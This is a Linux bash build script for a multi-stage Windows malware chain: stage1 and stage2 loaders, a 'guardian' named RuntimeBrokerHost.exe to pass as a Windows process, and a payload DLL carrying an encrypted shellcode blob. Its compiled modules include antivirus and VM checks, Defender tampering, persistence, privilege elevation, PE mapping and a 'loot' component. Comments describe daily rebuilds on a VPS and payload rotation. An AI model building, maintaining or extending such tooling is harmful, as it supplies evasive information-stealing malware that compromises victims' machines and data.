#!/usr/bin/env bash
# build.sh — Linux build of the full chain (stage1, stage2, guardian, payload DLL).
#
# Uses clang-cl + lld-link against the packaged windows-msvc-sysroot, so the
# VPS can rebuild the chain daily with zero Windows tooling. Mirrors
# build.bat's targets; /GL /LTCG /guard:cf are dropped (clang-cl has no LTCG,
# and the chain must stay CFG-free for mapped execution — see cfg_thunk.cpp).
#
# IMPORTANT: clang-cl's MSVC driver parses any argument starting with "/" as
# an option — an absolute input path like /opt/src/main.cpp is read as /O plus
# a value and the input disappears ("no input files"). Everything therefore
# runs from the repo root with relative paths.
#
# Environment (setup.sh sets these):
#   MSVC_SYSROOT  — dir containing include/ and lib/x86_64-unknown-windows-msvc/
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
cd "$ROOT"

BUILD="build/linux"
OUT="out"
SYSROOT="${MSVC_SYSROOT:-/opt/msvc-sysroot/windows-msvc-sysroot}"
INC="$SYSROOT/include"
LIB="$SYSROOT/lib/x86_64-unknown-windows-msvc"
TRIPLE="x86_64-pc-windows-msvc"

CC="clang-cl"
LINK="lld-link"
RC="llvm-rc"

CLANG_INCS=("/I$INC" "/I$INC/c++/msvcstl")

mkdir -p "$BUILD" "$OUT"

if [[ ! -d "$INC" || ! -d "$LIB" ]]; then
    echo "[!] sysroot not found at $SYSROOT — run setup.sh first" >&2
    exit 1
fi

export LIB="$LIB"

CFLAGS=(
    --target="$TRIPLE" /nologo /W4 /permissive- /O2 /MT /GS /Gy /EHsc
    /Zc:inline /Zc:strictStrings /Zc:throwingNew
    /D"_CRT_SECURE_NO_WARNINGS" /D"_WINSOCK_DEPRECATED_NO_WARNINGS"
    /D"NOMINMAX" /D"_WIN32_WINNT=0x0A00" /D"WIN32_LEAN_AND_MEAN"
    /D"_ALLOW_COMPILER_AND_STL_VERSION_MISMATCH"
)

COMMON_SOURCES=(encoded_strings gate vm_check av_check process session defender network pe_check persistence elevate pe_map cfg_thunk)

COMMON_OBJECTS=()
for s in "${COMMON_SOURCES[@]}"; do
    if [[ ! -f "$BUILD/common_$s.obj" || "src/common/$s.cpp" -nt "$BUILD/common_$s.obj" ]]; then
        echo "[+] compiling common/$s.cpp"
        "$CC" "${CFLAGS[@]}" "${CLANG_INCS[@]}" /I"src/common" /c "src/common/$s.cpp" /Fo"$BUILD/common_$s.obj"
    fi
    COMMON_OBJECTS+=("$BUILD/common_$s.obj")
done

LDFLAGS=(/DYNAMICBASE /NXCOMPAT /INCREMENTAL:NO /OPT:REF /OPT:ICF)
LIBS=(winhttp.lib advapi32.lib shell32.lib ole32.lib oleaut32.lib taskschd.lib version.lib shlwapi.lib kernel32.lib crypt32.lib)

# --- resources ---------------------------------------------------------------
echo "[+] generating build resources"
python3 tools/gen_build_resources.py
if [[ "tools/gen_build_resources.py" -nt "build/linux/version.res" || ! -f "build/linux/version.res" ]]; then
    "$RC" /I "$INC" /FO "build/linux/version.res" "build/version_generated.rc"
fi

# --- stage 1 -----------------------------------------------------------------
echo "[+] compiling stage1"
"$CC" "${CFLAGS[@]}" "${CLANG_INCS[@]}" /I"src/common" /I"src/stage1" /c "src/stage1/stage1_main.cpp" /Fo"$BUILD/stage1_main.obj"
echo "[+] linking stage1"
"$LINK" /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup "${LDFLAGS[@]}" \
    /OUT:"$OUT/stage1.exe" "$BUILD/stage1_main.obj" "${COMMON_OBJECTS[@]}" \
    "build/linux/version.res" "${LIBS[@]}"

# --- stage 2 -----------------------------------------------------------------
echo "[+] compiling stage2"
"$CC" "${CFLAGS[@]}" "${CLANG_INCS[@]}" /I"src/common" /I"src/stage2" /c "src/stage2/stage2_main.cpp" /Fo"$BUILD/stage2_main.obj"
"$CC" "${CFLAGS[@]}" "${CLANG_INCS[@]}" /I"src/common" /I"src/stage2" /c "src/stage2/loot.cpp" /Fo"$BUILD/stage2_loot.obj"
echo "[+] linking stage2"
"$LINK" /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup "${LDFLAGS[@]}" \
    /OUT:"$OUT/stage2.exe" "$BUILD/stage2_main.obj" "$BUILD/stage2_loot.obj" "${COMMON_OBJECTS[@]}" \
    "build/linux/version.res" "${LIBS[@]}" bcrypt.lib

# --- guardian ----------------------------------------------------------------
echo "[+] compiling guardian"
"$CC" "${CFLAGS[@]}" "${CLANG_INCS[@]}" /I"src/common" /I"src/guardian" /c "src/guardian/guardian_main.cpp" /Fo"$BUILD/guardian_main.obj"
echo "[+] linking guardian"
"$LINK" /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup "${LDFLAGS[@]}" \
    /OUT:"$OUT/RuntimeBrokerHost.exe" "$BUILD/guardian_main.obj" "${COMMON_OBJECTS[@]}" \
    "build/linux/version.res" "${LIBS[@]}"

# --- payload DLL -------------------------------------------------------------
echo "[+] compiling payload DLL"
"$CC" "${CFLAGS[@]}" /LD "${CLANG_INCS[@]}" /I"src/common" /I"src/payload" /I"src/payload/generated" \
    /c "src/payload/payload_main.cpp" /Fo"$BUILD/payload_main.obj"
echo "[+] linking payload DLL"
"$LINK" /DLL /SUBSYSTEM:WINDOWS,6.00 "${LDFLAGS[@]}" \
    /DEF:"src/payload/generated/payload.def" \
    /OUT:"$OUT/RuntimeBrokerHost.dll" "$BUILD/payload_main.obj" \
    "src/payload/generated/shellcode_blob.obj" \
    "src/payload/generated/shellcode_key.obj" \
    "src/payload/generated/shellcode_size.obj" \
    kernel32.lib

# --- stage bins --------------------------------------------------------------
echo "[+] converting stage EXEs to .bin"
python3 tools/pe_to_bin.py --in "$OUT/stage1.exe" --out "$OUT/stage1.bin" --magic
python3 tools/pe_to_bin.py --in "$OUT/stage2.exe" --out "$OUT/stage2.bin" --magic

# --- slots manifest for VPS-side rotation ------------------------------------
echo "[+] generating slots.json"
python3 tools/gen_slots.py

echo
echo "[+] build successful (linux/clang-cl)"
stat -c '    %n: %s bytes' "$OUT/stage1.bin" "$OUT/stage2.bin" "$OUT/RuntimeBrokerHost.exe" "$OUT/RuntimeBrokerHost.dll"
